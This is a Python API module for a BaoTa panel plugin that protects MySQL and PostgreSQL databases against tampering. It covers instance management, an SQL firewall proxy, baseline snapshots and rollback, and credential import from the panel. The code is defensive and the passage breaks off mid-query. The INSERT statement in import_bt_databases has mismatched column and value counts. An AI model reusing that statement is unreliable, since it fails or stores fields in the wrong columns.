# -*- coding: utf-8 -*-
"""
数据库防篡改面板 API 片段（MySQL / PostgreSQL）
=============================================
集成方式：
  1. 本文件复制到插件根目录为 db_guard_panel_api.py，并将 db_guard/ 包目录复制到 <插件根>/db_guard/；
  2. 在 tamper_guard_main.py 顶部 import db_guard_panel_api，并让 tamper_guard_main 继承 DbGuardApiMixin
     （若已继承 PrehookApiMixin，写成 class tamper_guard_main(prehook_panel_api.PrehookApiMixin, db_guard_panel_api.DbGuardApiMixin):）；
  3. 前端页面 dbg.js / dbg.css 通过宝塔原生 /plugin_name/static/... 路径加载（与 static/js/main.js 一致）。
"""
import os
import sys
import csv
import io
import json
import time
import sqlite3

_CORE_OVERRIDE = None
_CONNECTOR_FACTORY_OVERRIDE = None
_ENGINE_SINGLETON = None
_ENGINE_KEY = None
_HERE = os.path.dirname(os.path.abspath(__file__))
_DB_PKG_DIR = None


def _find_db_pkg_dir():
    global _DB_PKG_DIR
    if _DB_PKG_DIR and os.path.isdir(_DB_PKG_DIR):
        return _DB_PKG_DIR
    for cand in (
        os.path.join(_HERE, 'db_guard'),
        os.path.join(os.path.dirname(_HERE), 'db_guard'),
        os.path.join(os.getcwd(), 'prehook_upgrade', 'db_guard'),
    ):
        if os.path.isdir(cand) and os.path.isfile(os.path.join(cand, 'sql_filter.py')):
            _DB_PKG_DIR = os.path.abspath(cand)
            return _DB_PKG_DIR
    # 包目录存在但文件在搜索路径中
    _DB_PKG_DIR = os.path.join(_HERE, 'db_guard')
    return _DB_PKG_DIR


def _ensure_db_imports():
    pkg = _find_db_pkg_dir()
    for p in (pkg, os.path.dirname(pkg)):
        if os.path.isdir(p) and p not in sys.path:
            sys.path.insert(0, p)


def _core():
    if _CORE_OVERRIDE is not None:
        return _CORE_OVERRIDE
    import tg_core
    return tg_core


def _ok(msg='ok', **data):
    d = {'status': True, 'msg': msg}
    d.update(data)
    return d


def _fail(msg):
    return {'status': False, 'msg': str(msg)}


def _arg(args, key, default=None):
    if args is None:
        return default
    if isinstance(args, dict):
        return args.get(key, default)
    try:
        if key in args:
            return args[key]
    except Exception:
        pass
    return default


def _rowdict(r):
    return dict(r) if not isinstance(r, dict) else dict(r)


def _ensure_db_tables():
    _ensure_db_imports()
    from db_baseline import migrate_db_guard
    con = _core().get_db()
    try:
        migrate_db_guard(con)
    finally:
        con.close()


def _engine():
    global _ENGINE_SINGLETON, _ENGINE_KEY
    _ensure_db_imports()
    from db_baseline import BaselineEngine
    core = _core()
    key = (id(core), _CONNECTOR_FACTORY_OVERRIDE)
    if _ENGINE_SINGLETON is None or _ENGINE_KEY != key:
        _ENGINE_SINGLETON = BaselineEngine(
            core, core.get_db, connector_factory=_CONNECTOR_FACTORY_OVERRIDE,
            notify=getattr(core, 'notify_alert', None),
        )
        _ENGINE_KEY = key
    return _ENGINE_SINGLETON


def _get_global_cfg():
    from supervisor import merge_db_guard_cfg
    try:
        raw = _core().load_config().get('db_guard_cfg')
    except Exception:
        raw = None
    return merge_db_guard_cfg(raw)


def _save_global_cfg(cfg):
    core = _core()
    full = core.load_config()
    full['db_guard_cfg'] = cfg
    core.save_config(full)


def _source_public(row):
    d = _rowdict(row)
    d.pop('password_enc', None)
    d['has_password'] = True
    d['proxy_running'] = bool(d.get('proxy_enabled')) and str(d.get('last_status', '')).startswith('SQL代理运行中')
    # 生成业务配置切换示例
    pport = int(d.get('proxy_port') or (13306 if d['engine'] == 'mysql' else 15432))
    real_port = int(d.get('port') or 3306)
    if d['engine'] == 'mysql':
        d['guide'] = {
            'wp_config': "define('DB_HOST', '127.0.0.1:%d');   // 原为 127.0.0.1:%d" % (pport, real_port),
            'general': "数据库主机 127.0.0.1，端口由 %d 改为 %d（回退直连时改回 %d 即可）" % (real_port, pport, real_port),
        }
    else:
        d['guide'] = {
            'general': "PostgreSQL 连接主机 127.0.0.1，端口由 %d 改为 %d（回退直连时改回 %d 即可）" % (real_port, pport, real_port),
            'jdbc': 'jdbc:postgresql://127.0.0.1:%d/%s' % (pport, d.get('dbname') or 'postgres'),
        }
    return d


def _pick_free_proxy_port(con, engine, preferred=None):
    base = int(preferred or (13306 if engine == 'mysql' else 15432))
    used = set(int(r[0]) for r in con.execute('SELECT proxy_port FROM db_guard_sources WHERE proxy_port>0').fetchall())
    used.update(int(r[0]) for r in con.execute('SELECT port FROM db_guard_sources').fetchall())
    p = base
    for _ in range(200):
        if p not in used:
            return p
        p += 1
    return base + 1000


def _parse_pk_whitelist(val):
    if val is None:
        return []
    if isinstance(val, list):
        return [x for x in val if str(x).strip() != ''][:5000]
    s = str(val).strip()
    if not s:
        return []
    if s.startswith('['):
        try:
            arr = json.loads(s)
            if isinstance(arr, list):
                return [x for x in arr if str(x).strip() != ''][:5000]
        except Exception:
            pass
    out = []
    for part in s.replace('\r', ',').replace('\n', ',').replace('，', ',').split(','):
        p = part.strip().strip("'\"")
        if p:
            out.append(p)
    return out[:5000]


class DbGuardApiMixin(object):
    # ------------------------------------------------------------------
    # 总览与全局配置
    # ------------------------------------------------------------------
    def get_db_guard_status(self, args):
        _ensure_db_tables()
        from db_connector import driver_info
        from sql_filter import rule_catalog
        con = _core().get_db()
        try:
            now = int(time.time())
            since = now - 86400
            sources = con.execute('SELECT * FROM db_guard_sources ORDER BY id').fetchall()
            pub_sources = [_source_public(s) for s in sources]
            pols = con.execute('SELECT id, source_id, kind, mode, enabled, last_status, snapshot_at, last_check_at FROM db_guard_policies').fetchall()
            running_proxies = sum(1 for s in pub_sources if s['proxy_running'])
            enabled_pols = sum(1 for p in pols if p['enabled'])
            snap_ok = sum(1 for p in pols if p['snapshot_at'])
            q1 = lambda sql, a=(): con.execute(sql, a).fetchone()[0]
            stats = {
                'sql_blocks_24h': q1("SELECT COUNT(*) FROM db_guard_logs WHERE log_type='sql_block' AND created_at>=?", (since,)),
                'sql_blocks_total': q1("SELECT COUNT(*) FROM db_guard_logs WHERE log_type='sql_block'"),
                'tamper_24h': q1("SELECT COUNT(*) FROM db_guard_logs WHERE log_type IN ('baseline_diff','content_threat','object_diff') AND action NOT IN ('capture_snapshot') AND verdict!='snapshot' AND created_at>=?", (since,)),
                'restores_24h': q1("SELECT COUNT(*) FROM db_guard_logs WHERE log_type='restore' AND verdict='restored' AND created_at>=?", (since,)),
                'threats_24h': q1("SELECT COUNT(*) FROM db_guard_logs WHERE log_type='content_threat' AND created_at>=?", (since,)),
                'unhandled': q1("SELECT COUNT(*) FROM db_guard_logs WHERE handled=0 AND log_type NOT IN ('sql_audit') AND verdict NOT IN ('snapshot')"),
            }
            # 趋势（近 12 小时 SQL 拦截与篡改检出）
            trend = []
            hour0 = now - (now % 3600)
            for i in range(11, -1, -1):
                h_start = hour0 - i * 3600
                trend.append({
                    'label': time.strftime('%H:00', time.localtime(h_start)),
                    'blocks': q1("SELECT COUNT(*) FROM db_guard_logs WHERE log_type='sql_block' AND created_at>=? AND created_at<?", (h_start, h_start + 3600)),
                    'tamper': q1("SELECT COUNT(*) FROM db_guard_logs WHERE log_type IN ('baseline_diff','content_threat','object_diff') AND verdict!='snapshot' AND created_at>=? AND created_at<?", (h_start, h_start + 3600)),
                })
            cfg = _get_global_cfg()
            # 守护是否在处理任务（近 5 分钟有无 check_at 更新 或 代理在运行）
            daemon_alive_hint = running_proxies > 0 or enabled_pols > 0
            return _ok(
                sources_count=len(pub_sources), running_proxies=running_proxies,
                policies_count=len(pols), enabled_policies=enabled_pols, snapshot_ready=snap_ok,
                stats=stats, trend=trend, drivers={'mysql': driver_info('mysql'), 'postgres': driver_info('postgres')},
                cfg_enabled=cfg['enabled'], auto_restore_enabled=cfg['auto_restore_enabled'],
                rule_catalog=rule_catalog(), daemon_hint=daemon_alive_hint,
            )
        finally:
            con.close()

    def get_db_guard_config(self, args):
        _ensure_db_tables()
        from sql_filter import rule_catalog
        cfg = _get_global_cfg()
        return _ok(config=cfg, rule_catalog=rule_catalog())

    def save_db_guard_config(self, args):
        from sql_filter import merge_sql_rules
        from supervisor import merge_db_guard_cfg
        cfg = _get_global_cfg()
        en = _arg(args, 'enabled', None)
        if en is not None:
            cfg['enabled'] = (en in (True, '1', 1, 'true', 'True'))
        ar = _arg(args, 'auto_restore_enabled', None)
        if ar is not None:
            cfg['auto_restore_enabled'] = (ar in (True, '1', 1, 'true', 'True'))
        if _arg(args, 'reset_default', None) in ('1', 1, True, 'true'):
            cfg['rules'] = merge_sql_rules({})
            _save_global_cfg(merge_db_guard_cfg(cfg))
            return _ok(msg='已恢复官方推荐默认 SQL 防火墙规则')
        rules_raw = _arg(args, 'rules', None)
        if rules_raw is not None:
            if isinstance(rules_raw, str):
                try:
                    rules_raw = json.loads(rules_raw)
                except Exception:
                    return _fail('rules 参数 JSON 解析失败')
            if isinstance(rules_raw, dict):
                cfg['rules'] = merge_sql_rules(rules_raw)
            else:
                return _fail('rules 必须是 JSON 对象')
        _save_global_cfg(merge_db_guard_cfg(cfg))
        return _ok(msg='数据库防护全局配置已保存（守护 2 秒内热加载规则）')

    def save_db_guard_rules(self, args):
        return self.save_db_guard_config(args)

    def get_db_guard_rules(self, args):
        return self.get_db_guard_config(args)

    def install_db_driver(self, args):
        from db_connector import install_driver
        engine = str(_arg(args, 'engine', 'mysql') or 'mysql').lower()
        if engine not in ('mysql', 'postgres'):
            return _fail('engine 只能是 mysql 或 postgres')
        res = install_driver(engine)
        return _ok(msg=res.get('msg', ''), **res) if res.get('ok') else _fail(res.get('msg', '安装失败'))

    # ------------------------------------------------------------------
    # 数据库实例管理
    # ------------------------------------------------------------------
    def get_db_sources(self, args):
        _ensure_db_tables()
        con = _core().get_db()
        try:
            rows = con.execute('SELECT * FROM db_guard_sources ORDER BY id').fetchall()
            return _ok(list=[_source_public(r) for r in rows])
        finally:
            con.close()

    def save_db_source(self, args):
        _ensure_db_tables()
        sid = _arg(args, 'id', None)
        engine = str(_arg(args, 'engine', 'mysql') or 'mysql').lower()
        if engine not in ('mysql', 'postgres'):
            return _fail('数据库类型只支持 mysql 或 postgres')
        host = str(_arg(args, 'host', '127.0.0.1') or '').strip()
        if not host or len(host) > 200 or any(ch in host for ch in (';', '\n', '\x00')):
            return _fail('数据库地址不合法')
        try:
            port = int(_arg(args, 'port', 3306 if engine == 'mysql' else 5432))
            assert 1 <= port <= 65535
        except Exception:
            return _fail('数据库端口不合法（1-65535）')
        name = str(_arg(args, 'name', '') or '').strip() or ('%s@%s:%d' % (engine, host, port))
        username = str(_arg(args, 'username', '') or '').strip()
        if not username:
            return _fail('请填写数据库账号 username')
        dbname = str(_arg(args, 'dbname', '') or '').strip()
        password = str(_arg(args, 'password', '') or '')
        proxy_enabled = _arg(args, 'proxy_enabled', None)
        proxy_port = _arg(args, 'proxy_port', None)

        eng = _engine()
        now = int(time.time())
        con = _core().get_db()
        try:
            old = None
            if sid:
                old = con.execute('SELECT * FROM db_guard_sources WHERE id=?', (int(sid),)).fetchone()
                if not old:
                    return _fail('实例不存在或已被删除')
            if proxy_port is not None and str(proxy_port).strip() != '':
                try:
                    pport = int(proxy_port)
                    assert 1 <= pport <= 65535
                except Exception:
                    return _fail('代理监听端口不合法')
                if host in ('127.0.0.1', 'localhost') and pport == port:
                    return _fail('代理端口不能与真实数据库端口相同（否则形成循环转发）')
            else:
                pport = int(old['proxy_port']) if old and old['proxy_port'] else _pick_free_proxy_port(con, engine)

            pw_enc = eng.box.encrypt_str(password) if password else (old['password_enc'] if old else '')
            if not pw_enc:
                return _fail('首次添加实例请填写数据库密码')

            p_en = old['proxy_enabled'] if old and proxy_enabled is None else (
                1 if proxy_enabled in (True, 1, '1', 'true', 'True') else 0)
            custom_rules = str(_arg(args, 'custom_rules_json', old['custom_rules_json'] if old else '') or '')
            if len(custom_rules) > 8000:
                return _fail('自定义规则过长')

            if old:
                con.execute(
                    'UPDATE db_guard_sources SET name=?, engine=?, host=?, port=?, username=?, password_enc=?, dbname=?, '
                    'proxy_enabled=?, proxy_listen_host=?, proxy_port=?, custom_rules_json=?, updated_at=? WHERE id=?',
                    (name, engine, host, port, username, pw_enc, dbname, p_en, '127.0.0.1', pport, custom_rules, now, old['id']),
                )
                new_id = old['id']
            else:
                cur = con.execute(
                    'INSERT INTO db_guard_sources (name, engine, host, port, username, password_enc, dbname, proxy_enabled, proxy_listen_host, proxy_port, custom_rules_json, created_at, updated_at) '
                    'VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?)',
                    (name, engine, host, port, username, pw_enc, dbname, p_en, '127.0.0.1', pport, custom_rules, now, now),
                )
                new_id = cur.lastrowid
            con.commit()
            msg = '实例已保存' + ('；SQL 代理将在 2 秒内自动启动/重载' if p_en else '')
            return _ok(msg=msg, id=new_id, proxy_port=pport)
        finally:
            con.close()

    def del_db_source(self, args):
        _ensure_db_tables()
        sid = _arg(args, 'id', None)
        if not sid:
            return _fail('缺少 id')
        con = _core().get_db()
        try:
            con.execute('DELETE FROM db_guard_policies WHERE source_id=?', (int(sid),))
            con.execute('DELETE FROM db_guard_sources WHERE id=?', (int(sid),))
            con.commit()
            return _ok(msg='实例及其关联防护策略已删除（数据库中的业务数据不受影响）')
        finally:
            con.close()

    def test_db_source(self, args):
        _ensure_db_tables()
        sid = _arg(args, 'id', None)
        eng = _engine()
        try:
            if sid:
                con = _core().get_db()
                try:
                    row = con.execute('SELECT * FROM db_guard_sources WHERE id=?', (int(sid),)).fetchone()
                    if not row:
                        return _fail('实例不存在')
                    src = _rowdict(row)
                    src['password'] = eng.box.decrypt_str(src.get('password_enc') or '')
                    if _arg(args, 'password', ''):
                        src['password'] = str(_arg(args, 'password'))
                finally:
                    con.close()
            else:
                engine = str(_arg(args, 'engine', 'mysql') or 'mysql')
                src = {
                    'engine': engine, 'host': str(_arg(args, 'host', '127.0.0.1')),
                    'port': int(_arg(args, 'port', 3306 if engine == 'mysql' else 5432)),
                    'username': str(_arg(args, 'username', '')), 'password': str(_arg(args, 'password', '')),
                    'dbname': str(_arg(args, 'dbname', '') or ''),
                }
            c = eng.get_connector(src)
            res = c.test_connection()
            if sid and res.get('ok'):
                con = _core().get_db()
                try:
                    con.execute('UPDATE db_guard_sources SET last_status=? WHERE id=?', (res['msg'], int(sid)))
                    con.commit()
                finally:
                    con.close()
            return _ok(msg=res.get('msg', ''), result=res) if res.get('ok') else _fail(res.get('msg', '连接失败'))
        except Exception as e:
            return _fail('连接测试异常: %s' % e)

    def toggle_db_source_proxy(self, args):
        _ensure_db_tables()
        sid = int(_arg(args, 'id', 0) or 0)
        enable = _arg(args, 'enable', None)
        pport = _arg(args, 'proxy_port', None)
        con = _core().get_db()
        try:
            row = con.execute('SELECT * FROM db_guard_sources WHERE id=?', (sid,)).fetchone()
            if not row:
                return _fail('实例不存在')
            cur_en = int(row['proxy_enabled'] or 0)
            new_en = (1 - cur_en) if enable is None else (1 if enable in (True, 1, '1', 'true', 'True') else 0)
            if pport and str(pport).strip():
                pport = int(pport)
                if pport == int(row['port']) and row['host'] in ('127.0.0.1', 'localhost'):
                    return _fail('代理端口不能与真实数据库端口相同')
            else:
                pport = int(row['proxy_port']) or _pick_free_proxy_port(con, row['engine'])
            con.execute('UPDATE db_guard_sources SET proxy_enabled=?, proxy_port=?, proxy_listen_host=?, updated_at=? WHERE id=?',
                        (new_en, pport, '127.0.0.1', int(time.time()), sid))
            con.commit()
            if new_en:
                return _ok(msg='已开启 SQL 防火墙代理（守护 2 秒内启动监听 127.0.0.1:%d）。请按页面提示将网站数据库连接端口改为 %d 以启用事中阻断；改回 %d 可立即回退直连。' % (pport, pport, int(row['port'])), proxy_port=pport)
            return _ok(msg='已关闭 SQL 防火墙代理（使用代理端口的业务请在改回原端口后继续使用）', proxy_port=pport)
        finally:
            con.close()

    # 宝塔面板数据库列表导入（密码在服务端内部传递，绝不返回给浏览器）
    def list_bt_databases(self, args):
        candidates = ['/www/server/panel/data/default.db', '/www/server/panel/data/db/sqlite.db']
        found = []
        for p in candidates:
            if not os.path.isfile(p):
                continue
            try:
                uri = 'file:%s?mode=ro' % p
                con = sqlite3.connect(uri, uri=True, timeout=3)
                try:
                    rows = con.execute('SELECT * FROM databases LIMIT 200').fetchall()
                    for r in rows:
                        d = dict(r)
                        if d.get('password'):
                            found.append({
                                'name': d.get('name', ''), 'username': d.get('username', ''),
                                'ps': d.get('ps', ''), 'key_id': '%s|%s|%s' % (d.get('name', ''), d.get('username', ''), p),
                                'source_file': p,
                            })
                except Exception:
                    pass
                finally:
                    con.close()
            except Exception:
                pass
        return _ok(list=found, panel_host_detected=len(found) > 0,
                   msg='' if found else '未检测到宝塔数据库列表文件（非宝塔环境或无权限读取 /www/server/panel/data/），请手动添加实例')

    def import_bt_databases(self, args):
        _ensure_db_tables()
        key_ids = _arg(args, 'key_ids', None)
        if isinstance(key_ids, str):
            key_ids = [x for x in key_ids.split(',') if x.strip()]
        if not key_ids:
            return _fail('请选择要导入的数据库')
        wanted = set(key_ids)
        res_list = self.list_bt_databases(None)
        items = res_list.get('list') or []
        by_key = {it['key_id']: it for it in items}
        eng = _engine()
        imported = 0
        errors = []
        con = _core().get_db()
        try:
            for kid in wanted:
                it = by_key.get(kid)
                if not it:
                    continue
                try:
                    ro = sqlite3.connect('file:%s?mode=ro' % it['source_file'], uri=True, timeout=3)
                    try:
                        rows = ro.execute('SELECT * FROM databases WHERE name=? AND username=?',
                                          (it['name'], it['username'])).fetchall()
                    finally:
                        ro.close()
                    if not rows:
                        continue
                    d = dict(rows[0])
                    pw = d.get('password') or ''
                    port = int(d.get('port') or 3306) if str(d.get('port') or '').isdigit() else 3306
                    host = str(d.get('host') or '127.0.0.1')
                    dbname = str(d.get('name') or '')
                    uname = str(d.get('username') or '')
                    exist = con.execute("SELECT id FROM db_guard_sources WHERE engine='mysql' AND host=? AND port=? AND username=? AND dbname=?",
                                        (host, port, uname, dbname)).fetchone()
                    pw_enc = eng.box.encrypt_str(pw)
                    now = int(time.time())
                    if exist:
                        con.execute('UPDATE db_guard_sources SET password_enc=?, updated_at=? WHERE id=?', (pw_enc, now, exist['id']))
                    else:
                        con.execute(
                            'INSERT INTO db_guard_sources (name, engine, host, port, username, password_enc, dbname, proxy_enabled, proxy_listen_host, proxy_port, created_at, updated_at) '
                            'VALUES (?,?,?,?,?,?,?,?,0,?,0,?,?)',
                            ('宝塔库-' + dbname, 'mysql', host, port, uname, pw_enc, dbname, '127.0.0.1', _pick_free_proxy_port(con, 'mysql'), now, now),
                        )
                    imported += 1
                except Exception as e:
                    errors.append('%s: %s' % (kid, e))
            con.commit()
            return _ok(msg='成功导入 %d 个数据库实例%s' % (imported, ('（%d 个失败）' % len(errors)) if errors else ''), imported=imported, errors=errors)
        finally:
            con.close()

    # ------------------------------------------------------------------
    # 元数据浏览与驱动状态
    # ------------------------------------------------------------------
    def get_db_meta(self, args):
        _ensure_db_tables()
        sid = _arg(args, 'source_id', None)
        if not sid:
            return _fail('缺少 source_id')
        con = _core().get_db()
        try:
            row = con.execute('SELECT * FROM db_guard_sources WHERE id=?', (int(sid),)).fetchone()
            if not row:
                return _fail('实例不存在')
            src = _rowdict(row)
        finally:
            con.close()
        eng = _engine()
        try:
            src['password'] = eng.box.decrypt_str(src.get('password_enc') or '')
        except Exception as e:
            return _fail(str(e))
        try:
            c = eng.get_connector(src)
            db_name = str(_arg(args, 'db_name', '') or src.get('dbname') or '')
            table_name = str(_arg(args, 'table_name', '') or '')
            if table_name and db_name:
                cols = c.list_columns(db_name, table_name)
                pk_default = next((x['name'] for x in cols if x['is_pk']), cols[0]['name'] if cols else '')
                return _ok(level='columns', columns=cols, pk_default=pk_default)
            if db_name:
                tables = c.list_tables(db_name)
                return _ok(level='tables', db_name=db_name, tables=tables)
            dbs = c.list_databases()
            return _ok(level='databases', databases=dbs)
        except Exception as e:
            return _fail('读取数据库元数据失败: %s: %s' % (type(e).__name__, str(e)[:300]))

    # ------------------------------------------------------------------
    # 基线保护策略管理
    # ------------------------------------------------------------------
    def get_db_policies(self, args):
        _ensure_db_tables()
        sid = _arg(args, 'source_id', None)
        con = _core().get_db()
        try:
            sql = ('SELECT p.*, s.name AS source_name, s.engine AS engine, s.host AS source_host, s.dbname AS source_db '
                   'FROM db_guard_policies p LEFT JOIN db_guard_sources s ON s.id=p.source_id')
            params = []
            if sid:
                sql += ' WHERE p.source_id=?'
                params.append(int(sid))
            sql += ' ORDER BY p.id DESC'
            rows = con.execute(sql, tuple(params)).fetchall()
            out = []
            for r in rows:
                d = _rowdict(r)
                d['pk_whitelist'] = d.get('pk_whitelist') or ''
                out.append(d)
            return _ok(list=out)
        finally:
            con.close()

    def save_db_policy(self, args):
        _ensure_db_tables()
        _ensure_db_imports()
        from db_connector import safe_ident, validate_where_filter
        sid = _arg(args, 'source_id', None)
        if not sid:
            return _fail('请选择数据库实例 source_id')
        kind = str(_arg(args, 'kind', 'table') or 'table')
        if kind not in ('table', 'account', 'object'):
            return _fail('策略类型 kind 只能是 table / account / object')
        mode = str(_arg(args, 'mode', 'monitor') or 'monitor')
        if mode not in ('monitor', 'restore', 'strict_rows'):
            return _fail('防护模式 mode 不合法')
        db_name = str(_arg(args, 'db_name', '') or '').strip()
        table_name = str(_arg(args, 'table_name', '') or '').strip()
        pk_col = str(_arg(args, 'pk_column', '') or '').strip()
        try:
            wf = validate_where_filter(_arg(args, 'where_filter', '') or '')
            if kind in ('table', 'object'):
                if not db_name or not table_name:
                    return _fail('请填写目标库名与表名')
                safe_ident(db_name, 'mysql')
                safe_ident(table_name, 'mysql')
            if pk_col:
                safe_ident(pk_col, 'mysql')
        except Exception as e:
            return _fail(str(e))
        if kind == 'table' and not pk_col:
            return _fail('行级保护必须指定主键字段（如 id），以便精确定位被篡改的行')

        pk_list = _parse_pk_whitelist(_arg(args, 'pk_whitelist', ''))
        pk_wl_str = json.dumps(pk_list, ensure_ascii=False) if pk_list else ''
        try:
            interval_sec = int(_arg(args, 'interval_sec', 60) or 60)
        except Exception:
            interval_sec = 60
        interval_sec = max(15, min(86400, interval_sec))
        en_scan = 1 if _arg(args, 'enable_content_scan', True) in (True, 1, '1', 'true', 'True', 'on') else 0
        purge = 1 if _arg(args, 'auto_purge_added', False) in (True, 1, '1', 'true', 'True') else 0
        default_name = ('%s.%s' % (db_name, table_name) if table_name else ('数据库账号权限基线' if kind == 'account' else '数据库对象基线'))
        name = str(_arg(args, 'name', '') or '').strip() or default_name

        pid = _arg(args, 'id', None)
        now = int(time.time())
        con = _core().get_db()
        try:
            old = con.execute('SELECT * FROM db_guard_policies WHERE id=?', (int(pid),)).fetchone() if pid else None
            # 目标选择条件变化时清空旧快照，下次巡检/手动操作重建，防止拿旧快照覆盖错误主键范围
            reset_snap = False
            if old:
                key_changed = any([
                    old['table_name'] != table_name, old['db_name'] != db_name,
                    old['pk_column'] != pk_col, old['where_filter'] != wf,
                    (old['pk_whitelist'] or '') != pk_wl_str, old['kind'] != kind,
                ])
                reset_snap = key_changed
            snap_at = 0 if reset_snap else (old['snapshot_at'] if old else 0)
            snap_mac = '' if reset_snap else (old['snapshot_mac'] if old else '')
            row_cnt = 0 if reset_snap else (old['row_count'] if old else 0)
            if old:
                con.execute(
                    'UPDATE db_guard_policies SET source_id=?, name=?, kind=?, db_name=?, table_name=?, pk_column=?, pk_whitelist=?, '
                    'where_filter=?, mode=?, enable_content_scan=?, auto_purge_added=?, interval_sec=?, enabled=?, snapshot_at=?, snapshot_mac=?, row_count=?, updated_at=? WHERE id=?',
                    (int(sid), name, kind, db_name, table_name, pk_col, pk_wl_str, wf, mode, en_scan, purge, interval_sec,
                     1 if _arg(args, 'enabled', True) in (True, 1, '1', 'true', 'True') else 0, snap_at, snap_mac, row_cnt, now, old['id']),
                )
                new_id = old['id']
            else:
                cur = con.execute(
                    'INSERT INTO db_guard_policies (source_id, name, kind, db_name, table_name, pk_column, pk_whitelist, where_filter, mode, enable_content_scan, auto_purge_added, interval_sec, enabled, snapshot_at, snapshot_mac, row_count, created_at, updated_at) '
                    'VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,0,"",0,?,?)',
                    (int(sid), name, kind, db_name, table_name, pk_col, pk_wl_str, wf, mode, en_scan, purge, interval_sec, 1, now, now),
                )
                new_id = cur.lastrowid
            con.commit()
            msg = '防护策略已保存' + ('（保护目标已变化，下次巡检将自动重建基线快照）' if reset_snap and old else '（首次巡检会自动建立初始基线）')
            return _ok(msg=msg, id=new_id)
        finally:
            con.close()

    def del_db_policy(self, args):
        _ensure_db_tables()
        pid = int(_arg(args, 'id', 0) or 0)
        con = _core().get_db()
        try:
            con.execute('DELETE FROM db_guard_policies WHERE id=?', (pid,))
            con.commit()
        finally:
            con.close()
        try:
            from db_baseline import snapshot_file_path
            fp = snapshot_file_path(_engine().snapshot_dir, pid)
            for f in (fp, fp + '.bak.gz'):
                if os.path.isfile(f):
                    os.remove(f)
        except Exception:
            pass
        return _ok(msg='策略已删除（不影响真实数据库数据）')

    def toggle_db_policy(self, args):
        _ensure_db_tables()
        pid = int(_arg(args, 'id', 0) or 0)
        en = _arg(args, 'enabled', None)
        con = _core().get_db()
        try:
            row = con.execute('SELECT enabled FROM db_guard_policies WHERE id=?', (pid,)).fetchone()
            if not row:
                return _fail('策略不存在')
            new_en = (1 - int(row[0])) if en is None else (1 if en in (True, 1, '1', 'true', 'True') else 0)
            con.execute('UPDATE db_guard_policies SET enabled=?, updated_at=? WHERE id=?', (new_en, int(time.time()), pid))
            con.commit()
            return _ok(msg='已启用策略' if new_en else '已暂停策略')
        finally:
            con.close()

    def capture_db_snapshot(self, args):
        _ensure_db_tables()
        pid = int(_arg(args, 'id', 0) or 0)
        con = _core().get_db()
        try:
            row = con.execute('SELECT * FROM db_guard_policies WHERE id=?', (pid,)).fetchone()
            if not row:
                return _fail('策略不存在')
            try:
                res = _engine().capture_snapshot(con, row)
                return _ok(msg='可信基线快照建立成功，共保护 %d 个对象' % res['row_count'], **res)
            except Exception as e:
                return _fail('建立快照失败: %s' % e)
        finally:
            con.close()

    def check_db_policy_now(self, args):
        _ensure_db_tables()
        pid = int(_arg(args, 'id', 0) or 0)
        do_restore = _arg(args, 'do_restore', True) in (True, 1, '1', 'true', 'True')
        con = _core().get_db()
        try:
            row = con.execute('SELECT * FROM db_guard_policies WHERE id=?', (pid,)).fetchone()
            if not row:
                return _fail('策略不存在')
            try:
                res = _engine().check_policy(con, row, do_restore=do_restore)
                return _ok(msg=res['message'], **res)
            except Exception as e:
                return _fail('巡检失败: %s: %s' % (type(e).__name__, str(e)[:300]))
        finally:
            con.close()

    def restore_db_policy(self, args):
        """手动一键回滚：无论策略模式为何，强制把快照中所有受保护行写回数据库"""
        _ensure_db_tables()
        pid = int(_arg(args, 'id', 0) or 0)
        con = _core().get_db()
        try:
            row = con.execute('SELECT * FROM db_guard_policies WHERE id=?', (pid,)).fetchone()
            if not row:
                return _fail('策略不存在')
            p = _rowdict(row)
            if not p.get('snapshot_at'):
                return _fail('尚未建立可信快照，无法执行恢复（请先点击「建立/更新快照」）')
            from db_baseline import load_snapshot
            snap, err = load_snapshot(_engine().snapshot_dir, pid, p.get('snapshot_mac'), _engine().box)
            if not snap:
                return _fail(err)
            try:
                c = _engine().get_connector_for_policy(con, p)
                n = 0
                if p['kind'] == 'table':
                    n = c.upsert_rows(p['db_name'], p['table_name'], p['pk_column'], snap.get('rows') or [])
                else:
                    return _fail('账号权限或结构策略请人工核对后处理，不支持盲目覆盖恢复')
                now = int(time.time())
                _engine()._log(con, p['source_id'], pid, p.get('engine') or '', 'restore', p['db_name'], p['table_name'],
                               '手动一键恢复', '管理员手动回滚到可信快照，共恢复 %d 行' % n, verdict='restored')
                con.execute("UPDATE db_guard_policies SET last_status='手动恢复完成', last_check_at=?, last_diff=? WHERE id=?",
                            (now, '手动恢复 %d 行至基线快照' % n, pid))
                con.commit()
                return _ok(msg='已从可信快照手动恢复 %d 行数据' % n, restored_rows=n)
            except Exception as e:
                return _fail('手动恢复执行失败: %s' % e)
        finally:
            con.close()

    # ------------------------------------------------------------------
    # 日志查询、导出、处理与模拟攻击测试
    # ------------------------------------------------------------------
    def _dbg_where(self, args):
        clauses, params = [], []
        lt = str(_arg(args, 'log_type', '') or '').strip()
        if lt and lt != 'all':
            allow_lt = ('sql_block', 'sql_audit', 'baseline_diff', 'content_threat', 'priv_change', 'object_diff', 'restore')
            if lt == 'tamper':
                clauses.append("log_type IN ('baseline_diff','content_threat','object_diff')")
            elif lt in allow_lt:
                clauses.append('log_type=?')
                params.append(lt)
        sid = _arg(args, 'source_id', None)
        if sid not in (None, '', 0, '0', 'all'):
            try:
                clauses.append('source_id=?')
                params.append(int(sid))
            except Exception:
                pass
        verdict = str(_arg(args, 'verdict', '') or '').strip()
        if verdict and verdict != 'all':
            clauses.append('verdict=?')
            params.append(verdict)
        handled = _arg(args, 'handled', 'all')
        if str(handled) in ('0', '1'):
            clauses.append('handled=?')
            params.append(int(handled))
        kw = str(_arg(args, 'keyword', '') or '').strip()
        if kw:
            like = '%' + kw[:100] + '%'
            clauses.append('(detail LIKE ? OR sql_text LIKE ? OR table_name LIKE ? OR db_name LIKE ?)')
            params.extend([like, like, like, like])
        where = (' WHERE ' + ' AND '.join(clauses)) if clauses else ''
        return where, params

    def get_db_guard_logs(self, args):
        _ensure_db_tables()
        page = max(1, int(_arg(args, 'page', 1) or 1))
        limit = max(5, min(100, int(_arg(args, 'limit', 20) or 20)))
        where, params = self._dbg_where(args)
        con = _core().get_db()
        try:
            total = con.execute('SELECT COUNT(*) FROM db_guard_logs' + where, tuple(params)).fetchone()[0]
            pages = max(1, (total + limit - 1) // limit)
            if page > pages:
                page = pages
            rows = con.execute(
                'SELECT l.*, s.name AS source_name FROM db_guard_logs l LEFT JOIN db_guard_sources s ON s.id=l.source_id'
